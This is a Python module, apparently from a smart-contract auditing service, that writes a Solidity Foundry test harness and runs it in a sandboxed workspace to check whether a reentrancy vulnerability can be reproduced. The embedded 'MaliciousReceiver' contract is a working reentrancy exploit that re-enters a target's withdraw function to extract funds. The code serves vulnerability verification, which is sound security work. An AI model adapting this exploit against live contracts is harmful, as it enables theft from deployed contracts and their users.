import os
import re
import time
from typing import Any, Dict, Optional
from app.core.config import settings, resolve_binary
from app.core.sandbox import ephemeral_workspace, generate_sandboxed_foundry_toml, execute_subcommand
from app.services.solc_resolver import resolve_solc_bin
from app.services.forge_parser import (
    detect_setup_failure,
    extract_gas_used,
    find_primary_contract_name,
    detect_contract_interfaces,
)

def generate_reentrancy_harness(
    contract_name: str,
    compiler_version: str,
    contract_source: str = ""
) -> str:
    ver = compiler_version.replace("v", "").strip() or "0.8.20"
    deposit_call, withdraw_call, reenter_call = detect_contract_interfaces(
        contract_source, contract_name
    )

    return f"""// SPDX-License-Identifier: MIT
pragma solidity ^{ver};

import "../src/{contract_name}.sol";

interface Vm {{
    function deal(address who, uint256 newBalance) external;
    function prank(address sender) external;
}}

contract MaliciousReceiver {{
    address public target;
    uint256 public attackCount;
    uint256 public amountToWithdraw;
    uint256 public initialAttackerBalance;
    uint256 public finalAttackerBalance;
    uint256 public initialTargetBalance;
    uint256 public finalTargetBalance;
    bool public reentrancyAttempted;
    bool public reentrancySucceeded;

    constructor(address _target) {{
        target = _target;
    }}

    function executeAttack() external payable {{
        require(msg.value > 0, "Zero deposit");
        amountToWithdraw = msg.value;
        initialAttackerBalance = address(this).balance - msg.value;
        initialTargetBalance = address(target).balance;

        (bool dSuccess, ) = target.call{{value: msg.value}}({deposit_call});
        require(dSuccess, "Initial deposit failed");

        (bool wSuccess, ) = target.call({withdraw_call});
        require(wSuccess, "Initial withdrawal failed");

        finalAttackerBalance = address(this).balance;
        finalTargetBalance = address(target).balance;
    }}

    receive() external payable {{
        if (attackCount < 1 && address(target).balance >= amountToWithdraw) {{
            attackCount++;
            reentrancyAttempted = true;
            (bool rSuccess, ) = target.call({reenter_call});
            reentrancySucceeded = rSuccess;
        }}
    }}
}}

contract {contract_name}_ReplayTest {{
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    {contract_name} target;
    MaliciousReceiver attacker;

    function setUp() public {{
        target = new {contract_name}();
        attacker = new MaliciousReceiver(address(target));

        vm.deal(address(this), 50 ether);
        (bool success, ) = address(target).call{{value: 10 ether}}({deposit_call});
        if (!success) {{
            payable(address(target)).transfer(10 ether);
        }}
    }}

    function test_exploit_replay() public {{
        vm.deal(address(attacker), 1 ether);
        vm.prank(address(attacker));
        attacker.executeAttack{{value: 1 ether}}();

        require(attacker.reentrancySucceeded(), "Reentrant call failed to execute (blocked or reverted)");
        require(attacker.finalAttackerBalance() > attacker.initialAttackerBalance() + 1 ether, "Attack failed to extract unauthorized funds");
        require(attacker.finalTargetBalance() < attacker.initialTargetBalance(), "Vault balance did not decrease");
    }}
}}
"""

async def execute_replay(
    contract_source: str,
    vulnerability_type: str,
    contract_name: str = "TargetContract",
    custom_harness: Optional[str] = None,
    compiler_version: str = "0.8.20",
    timeout_seconds: int = 30,
) -> Dict[str, Any]:
    """
    Executes a targeted exploit replay test in an isolated ephemeral workspace.
    """
    start_time = time.time()

    forge_bin = resolve_binary("forge", settings.FORGE_BIN_PATH)
    if not forge_bin:
        duration_ms = int((time.time() - start_time) * 1000)
        return {
            "result_state": "INCONCLUSIVE",
            "status": "failed",
            "execution_trace": "Foundry (forge) binary is not installed or not available on the execution path.",
            "gas_used": None,
            "duration_ms": duration_ms,
            "stdout": "",
            "stderr": "Forge executable not found on remote worker.",
            "error_message": "Forge tool unavailable.",
            "failure_kind": "forge_unavailable",
        }

    clean_name = find_primary_contract_name(contract_source, contract_name)
    solc_bin = resolve_solc_bin(compiler_version)

    with ephemeral_workspace(prefix="replay_") as tmpdir:
        src_path = os.path.join(tmpdir, "src", f"{clean_name}.sol")
        with open(src_path, "w", encoding="utf-8") as f:
            f.write(contract_source)

        foundry_toml = generate_sandboxed_foundry_toml(solc_bin)
        with open(os.path.join(tmpdir, "foundry.toml"), "w", encoding="utf-8") as f:
            f.write(foundry_toml)

        harness_content = custom_harness or generate_reentrancy_harness(
            clean_name, compiler_version, contract_source
        )
        test_path = os.path.join(tmpdir, "test", "ExploitReplay.t.sol")
        with open(test_path, "w", encoding="utf-8") as f:
            f.write(harness_content)

        env = os.environ.copy()
        if solc_bin:
            env["PATH"] = os.path.dirname(solc_bin) + os.pathsep + env.get("PATH", "")

        cmd = [forge_bin, "test", "-vvv"]
        if solc_bin:
            cmd.extend(["--use", solc_bin.replace(os.sep, "/")])

        returncode, stdout, stderr, timed_out = execute_subcommand(
            cmd=cmd,
            cwd=tmpdir,
            timeout_seconds=timeout_seconds,
            env=env,
        )

        duration_ms = int((time.time() - start_time) * 1000)

        if timed_out:
            return {
                "result_state": "INCONCLUSIVE",
                "status": "failed",
                "execution_trace": f"Execution exceeded sandbox timeout ({timeout_seconds}s).",
                "gas_used": None,
                "duration_ms": duration_ms,
                "stdout": stdout,
                "stderr": "TimeoutExpired",
                "error_message": "EVM execution timed out.",
                "failure_kind": "timeout",
            }

        gas_used = extract_gas_used(stdout)

        # Detect setup failure
        if detect_setup_failure(stdout, stderr):
            return {
                "result_state": "INCONCLUSIVE",
                "status": "failed",
                "execution_trace": stdout or stderr,
                "gas_used": None,
                "duration_ms": duration_ms,
                "stdout": stdout,
                "stderr": stderr,
                "error_message": "Test setUp() failed — cannot determine exploit result.",
                "failure_kind": "setup_failure",
            }

        if returncode == 0 and "[PASS]" in stdout:
            result_state = "REPRODUCED"
            status_text = "completed"
            error_msg = None
            failure_kind = None
        elif "[FAIL" in stdout:
            if re.search(r"Initial withdrawal failed", stdout, re.IGNORECASE):
                result_state = "TEST_EXECUTION_FAILED"
                status_text = "failed"
                error_msg = (
                    "The initial withdrawal call reverted before the exploit assertion could complete."
                )
                failure_kind = "harness_revert"
            elif re.search(r"Reentrant call failed to execute|Attack failed to extract unauthorized funds", stdout, re.IGNORECASE):
                result_state = "NOT_REPRODUCED"
                status_text = "completed"
                error_msg = None
                failure_kind = None
            else:
                result_state = "TEST_EXECUTION_FAILED"
                status_text = "failed"
                error_msg = "Foundry test assertion failed; exploit outcome is not safe to infer."
                failure_kind = "assertion_failure"
        elif "Compiler run successful!" not in stdout and returncode != 0:
            result_state = "INCONCLUSIVE"
            status_text = "failed"
            error_msg = f"Foundry compilation failed: {stderr or stdout[:300]}"
            failure_kind = "compilation_error"
        else:
            result_state = "INCONCLUSIVE"
            status_text = "failed"
            error_msg = f"Execution inconclusive. Output: {stdout[:300]}"
            failure_kind = "unknown"

        return {
            "result_state": result_state,
            "status": status_text,
            "execution_trace": stdout or stderr,
            "gas_used": gas_used,
            "duration_ms": duration_ms,
            "stdout": stdout,
            "stderr": stderr,
            "error_message": error_msg,
            "failure_kind": failure_kind,
        }

